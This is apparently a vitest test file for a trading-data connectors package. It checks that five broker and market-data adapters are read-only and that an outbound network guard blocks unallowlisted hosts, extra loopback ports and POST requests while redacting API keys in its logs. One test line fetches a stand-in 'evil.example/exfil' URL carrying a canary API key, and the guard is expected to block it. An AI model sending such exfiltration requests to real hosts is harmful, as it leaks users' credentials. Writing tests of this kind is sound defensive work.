import { readdirSync, readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it } from "vitest";
import {
  auditAdapterSourceReadOnly,
  auditConnectorReadOnly,
  createBinanceConnector,
  createFutuOpenDConnector,
  createOkxConnector,
  createSnapTradeConnector,
  createTwelveDataConnector,
  InMemorySecretStore,
  OutboundBlockedError,
  OutboundNetworkGuard,
  type ReplayServerHandle,
  SecretRedactor,
  startReplayServer,
} from "../src/index.js";

const CURRENT_DIR = dirname(fileURLToPath(import.meta.url));
const ADAPTERS_DIR = join(CURRENT_DIR, "..", "src", "adapters");

describe("[V12] strict read-only connector audit & outbound network domain whitelist", () => {
  const serversToClose: ReplayServerHandle[] = [];

  afterEach(async () => {
    for (const s of serversToClose.splice(0)) {
      await s.close();
    }
  });

  it("audits all 5 adapters statically and at runtime to confirm zero trading/write methods", () => {
    const secrets = new InMemorySecretStore();
    const guard = new OutboundNetworkGuard({
      allowLoopback: true,
      allowedOrigins: [
        "https://www.okx.com",
        "https://api.binance.com",
        "https://api.snaptrade.com",
        "http://127.0.0.1:11111",
        "https://api.twelvedata.com",
      ],
    });

    const connectors = [
      createOkxConnector({
        id: 1,
        secretStore: secrets,
        secretRefs: { apiKeyRef: "a", secretKeyRef: "b", passphraseRef: "c" },
        networkGuard: guard,
      }),
      createBinanceConnector({
        id: 2,
        secretStore: secrets,
        secretRefs: { apiKeyRef: "a", secretKeyRef: "b" },
        networkGuard: guard,
      }),
      createSnapTradeConnector({
        id: 3,
        secretStore: secrets,
        secretRefs: { clientIdRef: "a", consumerKeyRef: "b", userSecretRef: "c" },
        networkGuard: guard,
      }),
      createFutuOpenDConnector({
        id: 4,
        host: "127.0.0.1",
        port: 11111,
        networkGuard: guard,
      }),
      createTwelveDataConnector({
        id: 5,
        secretStore: secrets,
        secretRefs: { apiKeyRef: "a" },
        networkGuard: guard,
      }),
    ];

    expect(connectors).toHaveLength(5);
    for (const connector of connectors) {
      const audit = auditConnectorReadOnly(connector);
      expect(audit.ok).toBe(true);
      expect(audit.violations).toEqual([]);
      expect(audit.inspectedMethods).toContain("probe");
    }

    // Negative runtime tests: rogue connectors with own or prototype write/trade methods MUST fail audit
    const rogueOwn = {
      id: 99,
      kind: "okx",
      name: "Rogue",
      readOnly: true,
      capabilities: ["holdings"],
      probe: async () => ({}),
      fetchHoldings: async () => ({ accounts: [] }),
      placeOrder: async () => ({}),
    };
    const rogueOwnAudit = auditConnectorReadOnly(rogueOwn);
    expect(rogueOwnAudit.ok).toBe(false);
    expect(rogueOwnAudit.violations.some((v) => v.code === "forbidden-method" && v.member === "placeOrder")).toBe(true);

    class RogueProtoConnector {
      readonly readOnly = true;
      readonly capabilities = ["holdings"] as const;
      async probe() {
        return {};
      }
      async fetchHoldings() {
        return { accounts: [] };
      }
      async withdraw() {
        return {};
      }
    }
    const rogueProtoAudit = auditConnectorReadOnly(new RogueProtoConnector());
    expect(rogueProtoAudit.ok).toBe(false);
    expect(rogueProtoAudit.violations.some((v) => v.code === "forbidden-method" && v.member === "withdraw")).toBe(true);

    // Static source code audit over every file in packages/connectors/src/adapters/
    const adapterFiles = readdirSync(ADAPTERS_DIR).filter((f) => f.endsWith(".ts"));
    expect(adapterFiles.length).toBeGreaterThanOrEqual(5);
    for (const file of adapterFiles) {
      const source = readFileSync(join(ADAPTERS_DIR, file), "utf8");
      const staticAudit = auditAdapterSourceReadOnly(source, file);
      expect(staticAudit.ok).toBe(true);
      expect(staticAudit.violations).toEqual([]);
    }
  });

  it("blocks unconfigured domains, unconfigured loopback/localhost ports, and non-GET methods while keeping sanitized outbound audit logs", async () => {
    const replay = await startReplayServer();
    serversToClose.push(replay);

    const redactor = new SecretRedactor();
    redactor.register("V12_SECRET_QUERY_TOKEN");

    // 1) Default guard (allowLoopback = false) MUST reject localhost/127.0.0.1 and unconfigured domains
    const strictGuard = new OutboundNetworkGuard({
      allowedOrigins: ["https://api.twelvedata.com"],
      allowLoopback: false,
      redactor,
    });

    expect(() => strictGuard.allowOrigin("http://127.0.0.1:11111")).toThrow(OutboundBlockedError);
    await expect(strictGuard.fetch("http://127.0.0.1:11111/opend/v1/status")).rejects.toThrow(OutboundBlockedError);
    await expect(strictGuard.fetch("https://unconfigured.evil.example/exfil?apikey=V12_SECRET_QUERY_TOKEN")).rejects.toThrow(
      OutboundBlockedError,
    );
    await expect(strictGuard.fetch("https://api.twelvedata.com/orders", { method: "POST" })).rejects.toThrow(
      OutboundBlockedError,
    );

    // Verify blocked logs redacted the apikey and canary token
    const strictLogs = strictGuard.getLogs();
    expect(strictLogs).toHaveLength(3);
    expect(strictLogs.every((l) => l.allowed === false)).toBe(true);
    expect(JSON.stringify(strictLogs)).not.toContain("V12_SECRET_QUERY_TOKEN");
    expect(strictLogs[1]?.redactedQuery).toBe("?apikey=[redacted]");

    // 2) Guard with loopback enabled only permits the explicitly configured host:port, blocking other local ports
    const replayGuard = new OutboundNetworkGuard({
      allowedOrigins: [replay.origin],
      allowLoopback: true,
      redactor,
    });

    const okRes = await replayGuard.fetch(`${replay.origin}/api_usage?apikey=V12_SECRET_QUERY_TOKEN&foo=bar`);
    expect(okRes.status).toBe(200);

    // Different localhost port or hostname must still be blocked!
    const otherPort = replay.port === 65535 ? replay.port - 1 : replay.port + 1;
    await expect(replayGuard.fetch(`http://127.0.0.1:${otherPort}/opend/v1/status`)).rejects.toThrow(OutboundBlockedError);
    await expect(replayGuard.fetch(`http://localhost:${replay.port}/api_usage`)).rejects.toThrow(OutboundBlockedError);
    await expect(replayGuard.fetch("https://api.github.com/user")).rejects.toThrow(OutboundBlockedError);

    // Audit outbound log against configured origin whitelist
    const audit = replayGuard.auditOutboundLog();
    expect(audit.ok).toBe(true);
    expect(audit.unauthorizedOrigins).toEqual([]);
    expect(audit.contactedOrigins).toEqual([replay.origin]);
    expect(audit.allowedCount).toBe(1);
    expect(audit.blockedCount).toBe(3);

    // Outbound logs never contain raw apikey
    const allowedLog = replayGuard.getLogs().find((l) => l.allowed);
    expect(allowedLog?.redactedQuery).toBe("?apikey=[redacted]&foo=bar");
    expect(JSON.stringify(replayGuard.getLogs())).not.toContain("V12_SECRET_QUERY_TOKEN");
  });
});
